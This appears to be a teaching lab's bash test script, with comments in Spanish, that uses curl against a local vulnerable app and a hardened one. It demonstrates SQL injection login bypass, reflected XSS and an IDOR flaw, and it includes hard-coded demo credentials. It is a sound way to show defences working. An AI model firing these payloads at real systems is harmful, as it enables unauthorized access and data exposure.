#!/usr/bin/env bash
# Pruebas reproducibles de las 3 vulnerabilidades, contra la app vulnerable (5000)
# y la app segura (5001). Requiere curl. Ejecutar con las dos apps corriendo.
#   Uso:  bash demos/pruebas.sh
set -u
VULN="http://127.0.0.1:5000"
SEG="http://127.0.0.1:5001"
linea(){ echo "============================================================"; }

probar_sqli(){
  local base="$1" nombre="$2"
  echo "[$nombre] SQL Injection en /login (bypass de autenticacion)"
  echo "Payload usuario: ' OR '1'='1' --"
  # -c guarda cookie de sesion; si el login tiene exito, redirige a /panel
  curl -s -c /tmp/ck_$nombre.txt -o /tmp/resp_$nombre.html -w "  HTTP %{http_code} -> %{redirect_url}\n" \
    --data-urlencode "usuario=' OR '1'='1' --" --data-urlencode "password=x" "$base/login"
  # Si quedo logueado, /panel devuelve 'Bienvenido'
  curl -s -b /tmp/ck_$nombre.txt "$base/panel" | grep -o "Bienvenido, [a-z.]*" | head -1
}

probar_xss(){
  local base="$1" nombre="$2"
  echo "[$nombre] XSS reflejado en /buscar"
  # primero loguear de forma legitima (admin) para tener sesion
  curl -s -c /tmp/ckx_$nombre.txt -o /dev/null --data-urlencode "usuario=admin" --data-urlencode "password=Admin.2026" "$base/login"
  local payload='<script>alert(1)</script>'
  echo "Payload q: $payload"
  echo "  Respuesta (fragmento):"
  curl -s -b /tmp/ckx_$nombre.txt "$base/buscar?q=$payload" | grep -i "Buscaste" | sed 's/^/    /'
}

probar_idor(){
  local base="$1" nombre="$2"
  echo "[$nombre] IDOR/BOLA en /embarque/<id>"
  # a.mendoza (uid 2) intenta ver el embarque 103, que pertenece a l.ramirez (uid 3)
  curl -s -c /tmp/cki_$nombre.txt -o /dev/null --data-urlencode "usuario=a.mendoza" --data-urlencode "password=Trafico.2026" "$base/login"
  echo "  a.mendoza (uid 2) solicita /embarque/103 (propietario uid 3):"
  curl -s -b /tmp/cki_$nombre.txt -w "  HTTP %{http_code}\n" "$base/embarque/103" | grep -iE "Cliente|No autorizado|403" | sed 's/^/    /'
}

linea; echo "### APP VULNERABLE (puerto 5000)"; linea
probar_sqli "$VULN" "vuln"; echo
probar_xss  "$VULN" "vuln"; echo
probar_idor "$VULN" "vuln"; echo

linea; echo "### APP SEGURA (puerto 5001)"; linea
probar_sqli "$SEG" "seg"; echo
probar_xss  "$SEG" "seg"; echo
probar_idor "$SEG" "seg"; echo
linea
echo "Esperado -> VULN: login bypass OK, <script> reflejado sin escapar, embarque 103 visible."
echo "Esperado -> SEG:  login bypass FALLA, script escapado (&lt;script&gt;), embarque 103 -> HTTP 403."
